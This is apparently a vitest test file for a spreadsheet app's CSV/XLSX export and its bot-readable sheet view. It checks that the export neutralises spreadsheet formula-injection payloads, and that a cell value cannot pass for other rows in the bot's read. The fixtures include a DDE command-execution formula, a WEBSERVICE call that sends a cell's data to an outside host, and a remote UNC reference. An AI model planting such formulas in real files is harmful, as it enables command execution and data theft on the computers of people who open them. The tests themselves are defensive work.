import { describe, expect, it } from "vitest";

import type { SheetState, SheetTab } from "../../shared/sheet.ts";
import { unzipText } from "../testing/zip-fixture.ts";
import { EXPORT_TEXT_LIMIT, ExportTooBig, sheetCsv, sheetXlsx } from "./export.ts";
import { sheetView, styleRanges } from "./outline.ts";

const by = { kind: "person", id: "p" } as const;
const tab = (id: string, name: string, cells: Record<string, string>): SheetTab =>
  ({ id, name, rows: 100, columns: 26, seq: 1, by, cells: Object.fromEntries(Object.entries(cells).map(([at, v]) => [at, { v, seq: 1, by }])) });
const sheet = (tabs: SheetTab[]): SheetState =>
  ({ id: "sht_0123456789abcdef", threadId: "t", title: "S", seq: 1, tabs, createdBy: by, createdAt: 0, updatedAt: 0 }) as unknown as SheetState;

describe("sheet exports", () => {
  it("writes live formulas only for what Sheets computes on its own tabs, and the rest as text", () => {
    const long = "A tab with a name longer than thirty-one";
    const files = unzipText(sheetXlsx(sheet([
      tab("t1", "Sheet1", { A1: "2", B1: "=SUM(A1:A2)", C1: '=WEBSERVICE("http://example.com/?"&A1)', D1: "=cmd|'/C calc'!A0", E1: "='\\\\host\\share\\[x.xlsx]S'!A1", F1: `='${long}'!A1*2` }),
      tab("t2", long, { A1: "5" }),
    ])));
    const xml = files["xl/worksheets/sheet1.xml"]!;
    expect(xml).toContain('<c r="B1"><f>SUM(A1:A2)</f><v>2</v></c>');
    expect(xml).toContain('<c r="C1" t="inlineStr"><is><t xml:space="preserve">=WEBSERVICE(&quot;http://example.com/?&quot;&amp;A1)</t></is></c>');
    expect(xml).toContain("<t xml:space=\"preserve\">=cmd|'/C calc'!A0</t>");
    expect(xml).toContain("<t xml:space=\"preserve\">='\\\\host\\share\\[x.xlsx]S'!A1</t>");
    expect(xml.match(/<f>/g)).toHaveLength(2);
    expect(xml).toContain(`<c r="F1"><f>'${long.slice(0, 31)}'!A1*2</f><v>10</v></c>`);
    expect(files["xl/workbook.xml"]).toContain(`<sheet name="${long.slice(0, 31)}"`);
  });

  it("keeps bold, fill and alignment, on empty cells too", () => {
    const data = sheet([{ ...tab("t1", "Sheet1", { A1: "Item", C1: "Price", C2: "4" }), formats: { C: { kind: "number", decimals: 1 } },
      styles: { A1: { bold: true, fill: "gray" }, B1: { bold: true, fill: "gray" }, C1: { bold: true, fill: "gray", align: "right" } } }]);
    const files = unzipText(sheetXlsx(data)), xml = files["xl/worksheets/sheet1.xml"]!, styles = files["xl/styles.xml"]!;
    expect(xml).toContain('<c r="B1" s="1"/>');
    expect(xml).toContain('<c r="C2" s="3"><v>4</v></c>');
    expect(styles.match(/<cellXfs count="4">(.*)<\/cellXfs>/)![1]).toBe(
      '<xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/>'
      + '<xf numFmtId="0" fontId="1" fillId="2" borderId="0" xfId="0" applyFont="1" applyFill="1"/>'
      + '<xf numFmtId="164" fontId="1" fillId="2" borderId="0" xfId="0" applyNumberFormat="1" applyFont="1" applyFill="1" applyAlignment="1"><alignment horizontal="right"/></xf>'
      + '<xf numFmtId="164" fontId="0" fillId="0" borderId="0" xfId="0" applyNumberFormat="1"/>');
    expect(styles).toContain('<fills count="3">');
  });

  it("writes a CSV a spreadsheet won't run", () => {
    const csv = sheetCsv(sheet([tab("t1", "Sheet1", { A1: "'-1+cmd|'/C calc'!A0", B1: "-3" })]), tab("t1", "Sheet1", { A1: "'-1+cmd|'/C calc'!A0", B1: "-3" }));
    expect(csv).toBe("'-1+cmd|'/C calc'!A0,-3\r\n");
  });
});

describe("an export's size", () => {
  it("stops a download whose cells add up to too much text", () => {
    const cells: Record<string, string> = { A1: "y".repeat(5_000) };
    for (let row = 2; row <= 4_100; row++) cells[`A${row}`] = "=A$1";
    const big = sheet([{ ...tab("t1", "Sheet1", cells), rows: 5_000 }]);
    expect(4_100 * 5_000).toBeGreaterThan(EXPORT_TEXT_LIMIT);
    expect(() => sheetCsv(big, big.tabs[0]!)).toThrow(ExportTooBig);
    expect(() => sheetXlsx(big)).toThrow(ExportTooBig);
  });
});

describe("a bot's read", () => {
  it("leaves cleared cells out of a read, its counts and the formulas over them", () => {
    const data = sheet([{ ...tab("t1", "Sheet1", { A1: "1", A2: "", B1: "=COUNTA(A1:A3)", C1: '=TEXTJOIN("-",FALSE,A1:A2)' }) }]);
    const view = sheetView(data);
    expect(view.text).toBe('Tab t1 "Sheet1": 100 rows × 26 columns, 3 filled\n1| A: 1 | B: =COUNTA(A1:A3) → 1 | C: =TEXTJOIN("-",FALSE,A1:A2) → 1');
    expect(view.whole).toBe(true);
    expect(sheetCsv(data, data.tabs[0]!)).toBe("1,1,1\r\n");
    expect(sheetView(data, { tab: data.tabs[0], seq: true }).text).toContain("2| A: (cleared) @1");
  });

  it("names styled cells as ranges", () => {
    const bold = { bold: true } as const, green = { fill: "green", align: "center" } as const;
    expect(styleRanges({ styles: { B1: bold, A1: bold, A2: green, B2: green, A3: green, B3: green, D3: green } })).toEqual(["A1:B1 bold", "A2:B3 green fill center", "D3 green fill center"]);
    expect(sheetView(sheet([{ ...tab("t1", "Sheet1", {}), styles: { A1: bold } }])).text).toBe('Tab t1 "Sheet1": 100 rows × 26 columns, 0 filled; styles A1 bold');
  });

  it("quotes a value with a line break or a |, so it can't pass for other cells or rows", () => {
    const view = sheetView(sheet([tab("t1", "Sheet1", { A1: "ok", B1: "x\n2| A: fake @9", C1: "a | B: =1" })]), { seq: true });
    expect(view.text.split("\n")).toEqual([
      'Tab t1 "Sheet1" @1: 100 rows × 26 columns, 3 filled',
      '1| A: ok @1 | B: "x\\n2| A: fake @9" @1 | C: "a | B: =1" @1',
    ]);
  });

  it("counts a read that cuts a long value as a part, and shows one cell read alone in full", () => {
    const long = "y".repeat(4_000);
    const data = sheet([tab("t1", "Sheet1", { A1: "short", B2: long })]);
    const whole = sheetView(data);
    expect(whole.whole).toBe(false);
    expect(whole.text).toContain("… (4000 characters; read tab t1 range B2 to see it whole)");
    const one = sheetView(data, { tab: data.tabs[0], from: { row: 1, col: 1 }, to: { row: 1, col: 1 }, seq: true });
    expect(one.text).toContain(`B: ${long} @1`);
    expect(sheetView(sheet([tab("t1", "Sheet1", { A1: "short" })])).whole).toBe(true);
  });
});
